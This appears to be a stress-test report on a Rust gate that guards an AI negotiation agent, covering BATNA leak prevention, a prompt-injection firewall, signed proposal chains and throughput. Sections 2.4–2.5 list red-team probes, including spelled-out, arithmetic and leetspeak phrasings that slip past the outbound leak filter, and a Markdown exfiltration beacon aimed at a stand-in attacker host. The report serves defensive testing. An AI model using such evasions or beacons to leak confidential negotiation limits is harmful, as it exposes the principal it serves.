# Negotiation Agent Stress-Test Report (`webmcp-gate v0.3.0`)

- **Date:** `2026-12-07`
- **Target Component:** `webmcp_gate::negotiation` (`NegotiationArbiter`, `SalesGovernancePolicy`, `BatnaEnvelope`, `MultiAttributeUtilityModel`, Outbound DLP Guard, Inbound OWASP ASI07 Firewall, Ed25519 Hash-Chain & Atomic AP2 `CartMandate` Compiler)
- **Executable Stress Suite:** [`tests/negotiation_agent_stress_suite.rs`](../tests/negotiation_agent_stress_suite.rs) (`8` stress harnesses, `1,300+` end-to-end multi-round sessions, `4,000+` Ed25519-signed proposals)
- **Safety Invariants:** `#![forbid(unsafe_code)]`, `#![deny(clippy::unwrap_used, clippy::expect_used)]`, zero floating-point arithmetic, zero network/LLM dependencies

---

## 1. Executive Summary

| Metric | Debug Result | Release (`--release`) Result | Verdict |
| :--- | :---: | :---: | :---: |
| **Stress Harnesses Passed** | `8 / 8` (`24.69s`) | `8 / 8` (`0.76s`) | **PASS** |
| **500-Session Monte Carlo Sweep** | `24,686 ms` (`2,440` proposals) | **`754 ms`** (`3,236` proposals/sec, 1 thread) | **PASS** |
| **8-Thread Concurrent Throughput (`800` sessions)** | `2,663 ms` (`300` sess/sec) | **`70 ms`** (**`11,428` sess/sec**, **`22,857` props/sec**) | **PASS** |
| **Cross-Run Cryptographic Determinism** | `100%` bit-identical hashes | `100%` bit-identical hashes (`70 ms` / `71 ms`) | **PASS** |
| **BATNA / Margin / Math / Round-Cap Breaches** | `0` across all `1,300+` sessions | `0` across all `1,300+` sessions | **PASS** |
| **Outbound DLP Direct & Obfuscated Leaks Blocked** | `20 / 20` (`0` secret echo, `0` false positives) | `20 / 20` (`0` secret echo, `0` false positives) | **PASS** |
| **Inbound OWASP ASI07 Attacks Blocked** | `11 / 11` patterns + `5 / 5` Unicode + exfil/secrets | `11 / 11` patterns + `5 / 5` Unicode + exfil/secrets | **PASS** |
| **Clippy (`-D warnings`) & `rustfmt`** | `0` warnings, clean | `0` warnings, clean | **PASS** |

---

## 2. Scenario-by-Scenario Stress Results

### 2.1 500-Session Monte Carlo Parameter Sweep (`stress_monte_carlo_parameter_sweep_500_negotiations`)
Swept `5` ZOPA regimes × `4` concession-decay schedules (`0%`, `15%`, `40%`, `100%`) × `5` utility profiles (`balanced`, `price_obsessed`, `terms_and_sla`, `asymmetric_pareto`, `strict_high_utility` at `min_utility = 6,500 bps`) × `5` quantity/tax profiles (`qty = 1..1,000`, `tax = 0..12,000`).

| ZOPA Regime | Sessions | Converged | Walkaway | HITL | Avg Rounds | Max Rounds | Avg Nash Product |
| :--- | :---: | :---: | :---: | :---: | :---: | :---: | :---: |
| `wide_positive` (`$95` max vs `$78` min) | `100` | `80` | `20` | `0` | `3.60` | `10` | `1,655,602` |
| `moderate_positive` (`$92` vs `$84`) | `100` | `80` | `20` | `0` | `3.60` | `10` | `2,186,437` |
| `tight_positive` (`$90` vs `$89`) | `100` | `80` | `20` | `0` | `3.60` | `10` | `2,164,182` |
| `knife_edge_zero` (`$90` vs `$90`, 0-cent ZOPA) | `100` | `80` | `20` | `0` | `3.60` | `10` | `2,042,327` |
| `negative_zopa` (`$82` vs `$90`, empty ZOPA) | `100` | **`0`** | **`100`** | `0` | `10.00` | `10` | `0` |

**Key Insight:**
- **100% (`80/80`) of feasible sessions** converged in every positive and knife-edge (`0`-cent width) ZOPA regime—even under `100%` concession decay.
- The `20/100` walkaways in positive regimes occurred **exclusively** on the `strict_high_utility` profile (`min_utility_bps = 6,500` for both buyer and seller under symmetric weights, where `buyer_u + seller_u ≈ 10,000 < 13,000`), confirming the arbiter refuses irrational `Accept` moves when utility floors are mutually infeasible.
- **Zero BATNA leaks** occurred in any `RedactedNegotiationView` or wire `NegotiationProposal` across all `2,440` proposals.

### 2.2 Adversarial Counterparty Tactics (`stress_adversarial_counterparty_tactics`)
- **Stubborn Anchor Buyer** (demanding `30%` off every round against a `14%` seller BATNA floor): Seller stepped monotonically toward its floor without breaching `$86.00/unit` and cleanly exited via `WalkawayBatna` once `effective_max_rounds = 8` was reached.
- **Oscillating / Whip-Saw Concession Cap Probe:** On Round 2 (`400 bps * 80% = 320 bps` decayed cap), a `+321 bps` jump was rejected fail-closed (`NegotiationPolicyViolation`), while an exact `+320 bps` concession succeeded.
- **Bait-and-Switch `Accept` Tamper:** Changing a single non-price attribute (`Net-20 -> Net-19`) on `Accept` failed closed (`Accept action parameters must match latest counterparty proposal verbatim`).
- **Below-Utility `Accept` Coercion:** An offer at the seller's exact BATNA price (`$86.00`) paired with punitive terms (`Net-90`, `1-day SLA`, `36-month warranty`, utility `1,500 < 4,500 bps`) was rejected fail-closed.
- **Single-Shot (`max_rounds = 1`) & Deep 40-Round Marathon (`max_rounds = 40`):** Single-round sessions walked away immediately after Round 1; the 40-round marathon verified an unbroken 40-link Ed25519 hash chain with concession cap decaying cleanly to `0 bps` and terminating on Round 41.

### 2.3 Governance, DoA, Volume Tiers & Give-Get Edge Cases (`stress_governance_doa_volume_tiers_and_give_get_edge_cases`)
- **Overlapping Volume Tiers:** Strictest cap (`.min()`) enforced fail-closed (`1,001 bps` rejected; `1,000 bps` accepted).
- **Gapped Volume Tiers:** Unmatched quantity (`40` in gap `31..=49`) rejected fail-closed.
- **Give-Get Quantity Bump -> DoA HITL Escalation:** When Seller's deterministic counter auto-adjusted `quantity` (`5 -> 20`) to satisfy a `GiveGetRule`, pushing `total_minor` past `max_autonomous_deal_minor` (`100,000`), `validate_and_sign_advisor_move` intercepted it and emitted `EscalateToHitl` (`TaskState::InputRequired`, `DoaApprovalTier::SalesManager`) instead of signing autonomously.
- **Lean 4 Theorem 1 Margin Ceiling Sweep:** `180 / 180` extreme `(cost, margin)` pairs up to `u64::MAX / 4` satisfied both ceiling soundness (`p * 10_000 >= cost * (10_000 + margin)`) and exact minimality (`(p - 1) * 10_000 < cost * (10_000 + margin)`).

### 2.4 Outbound DLP & Red-Team Evasion Probes (`stress_outbound_dlp_and_red_team_evasion_probes`)
- **Blocked (`20 / 20`):** Minor units (`96050`, `8400`), comma-formatted (`96,050`, `8,400`), major currency (`$960.50`, `$84`, `84.00`), ZWSP/Bidi/Plane-14 obfuscated numbers & phrases, confidential markers (case/whitespace-varied), explicit leak phrases, high-risk paraphrased leaks, and paired medium-risk phrases (`9,000 bps >= 7,500`). Zero secret values were echoed in any error message.
- **False-Positive Immunity (`0 / 5` false positives):** Legitimate numeric substrings (`#196050`, `960501`, `84009`, `8.4005%`) passed cleanly.
- **Red-Team Boundary Probes (Documented Limitations of Zero-LLM Heuristic DLP):**
  - `single_medium_phrase_4500bps` (`"hard limit"`): Not blocked alone (`4,500 < 7,500 bps` threshold, by design to prevent false positives; paired medium phrases block at `9,000 bps`).
  - `spelled_out_words` (`"nine hundred sixty dollars and fifty cents"`), `arithmetic_hint` (`"one dollar less than 961.50"`), and `leetspeak_phrase` (`"m4x budg3t"`): Not blocked by the offline deterministic heuristic alone.

### 2.5 Inbound OWASP ASI07 Firewall (`stress_inbound_owasp_asi07_prompt_injection_firewall`)
- Blocked `11 / 11` `FORBIDDEN_INJECTION_PATTERNS` (`ToolPoisoningDetected`) and `5 / 5` invisible/Bidi/Plane-14/Variation-Selector/Soft-Hyphen Unicode smuggling payloads (`InvisibleUnicodeDetected`).
- Neutralized Markdown exfiltration beacons (`![leak](https://attacker.evil/...)`), raw `<script>` tags, and compact-JSON credentials (`ghp_...`, `postgres://...`).
- Enforced exact `MAX_NEGOTIATION_RATIONALE_CHARS` boundary (`2,000` accepted, `2,001` rejected).

### 2.6 Cryptographic Chain, Replay, Expiry & AP2 Settlement (`stress_cryptographic_chain_replay_expiry_and_cart_compilation`)
- Rejected forged Ed25519 signatures, tampered `signer_kid`, 1-cent `total_minor` tamper, hash-chain forks, round replays, cross-session proposal injection, exact TTL expiration (`now == expires_at_unix`), `proposal_ttl_secs == 0`, `u64::MAX` timestamp overflow, and non-`Accept` `CartMandate` compilation.
- Compiled a valid `Accept` proposal into a dual-signed AP2 `CartMandate` and settled `SalesGateOutcome::Authorized` through `verify_ap2_checkout_gate`.

### 2.7 Arithmetic Overflow & Extreme Boundaries (`stress_arithmetic_overflow_and_extreme_boundaries`)
- All `u64::MAX` subtotal, total, and `GrossMarginFloor` overflows failed closed cleanly.
- Extreme utility inputs (`u16::MAX`, `0`, equal anchors) bounded safely in `0..=10_000`.
- `concession_cap_for_round(10_000, 1, u32::MAX)` short-circuited cleanly at `cap == 0` in **`20 µs`** (release) / `208 µs` (debug).

### 2.8 Multi-Threaded Concurrent Throughput & Determinism (`stress_concurrent_multithreaded_throughput_800_sessions`)
- `8` OS threads × `100` sessions (`800` concurrent negotiations, `1,600` Ed25519-signed & verified proposals):
  - **Release:** `70 ms` (Run 1) and `71 ms` (Run 2) -> **`11,428 sessions/sec`**, **`22,857 proposals/sec`**.
  - **Determinism:** All `800` final proposal SHA-256 hashes were **100% bit-identical** across both multi-threaded runs.

---

## 3. Architectural Findings & Recommendations

1. **Buyer-Side `GiveGetRule` Asymmetry in `propose_deterministic_counter`:**
   - **Observation:** In `src/negotiation.rs`, the Seller branch of `propose_deterministic_counter` automatically adjusts non-price levers (`payment_net_days`, `quantity`, `warranty_months`) when a `GiveGetRule` is triggered, whereas the Buyer branch does not. When a Buyer's `SalesGovernancePolicy` contains a `GiveGetRule`, the deterministic advisor safely falls back to `RejectWalkaway` (preserving safety, zero policy violations).
   - **Recommendation:** If Buyer-side `GiveGetRule` policies are adopted for deterministic simulations, mirror the non-price lever adjustment logic in the Buyer branch.
2. **Defense-in-Depth for Paraphrased / Spelled-Out DLP Evasion:**
   - **Observation:** The zero-LLM `DeterministicHeuristicClassifier` intentionally focuses on exact/formatted numbers, confidential markers, and explicit/high-risk phrases; spelled-out numbers, arithmetic hints, and leetspeak are not caught by regex-free heuristics alone.
   - **Rationale & Trade-off:** Because `BatnaEnvelope` is structurally isolated from `RedactedNegotiationView` (never serialized into LLM context), an LLM advisor cannot leak raw BATNA numbers it never sees. For high-stakes production deployments where an advisor might infer or paraphrase approximate ceilings from multi-turn context, attach a calibrated System-1 `SemanticRiskClassifier` (e.g., Jev) alongside `scan_outbound_for_reservation_leakage`.

---

## 4. Verification Command Receipts

- **Formatting:** `rustfmt --edition 2024 tests/negotiation_agent_stress_suite.rs` -> **EXIT 0**
- **Strict Clippy:** `cargo clippy --no-deps --test negotiation_agent_stress_suite -- -D warnings` -> **EXIT 0** (`0` warnings)
- **Debug Stress Run:** `cargo test --test negotiation_agent_stress_suite -- --nocapture` -> **EXIT 0** (`8 passed; 0 failed; finished in 24.69s`)
- **Release Stress Benchmark:** `cargo test --release --test negotiation_agent_stress_suite -- --nocapture` -> **EXIT 0** (`8 passed; 0 failed; finished in 0.76s`)
